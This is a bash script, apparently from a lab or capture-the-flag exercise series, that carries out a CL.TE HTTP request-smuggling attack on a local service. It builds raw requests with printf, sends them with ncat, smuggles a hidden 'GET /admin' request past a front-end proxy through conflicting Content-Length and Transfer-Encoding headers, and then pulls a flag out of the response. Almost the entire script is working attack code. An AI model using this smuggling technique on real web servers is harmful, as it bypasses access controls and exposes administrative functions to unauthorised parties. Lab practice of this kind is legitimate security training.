#!/usr/bin/env bash
# 32 CL.TE request smuggling from a Kali terminal: hand-written raw requests with printf, sent with ncat.
# (Burp Repeater with "Update Content-Length" off is the GUI way; curl normalises headers, so it can't do this.)
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
F="127.0.0.1 5003"
printf 'GET /admin HTTP/1.1\r\nHost: lab\r\n\r\n' | ncat -i 2 $F 2>/dev/null | head -1 || true
body=$'0\r\n\r\nGET /admin HTTP/1.1\r\nX-Ignore: '
printf 'POST / HTTP/1.1\r\nHost: lab\r\nContent-Length: %d\r\nTransfer-Encoding: chunked\r\n\r\n%s' "${#body}" "$body" > /tmp/wk/w32.req
echo "[*] attack request (Content-Length ${#body} covers the smuggled prefix; the back-end stops at chunk 0):"
cat -A /tmp/wk/w32.req | sed 's/^/    /'
ncat -i 2 $F < /tmp/wk/w32.req 2>/dev/null | head -1 || true
sleep 0.3
printf 'GET / HTTP/1.1\r\nHost: lab\r\n\r\n' | ncat -i 2 $F 2>/dev/null | tee /tmp/wk/w32 | head -3 || true
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w32 | head -1)"
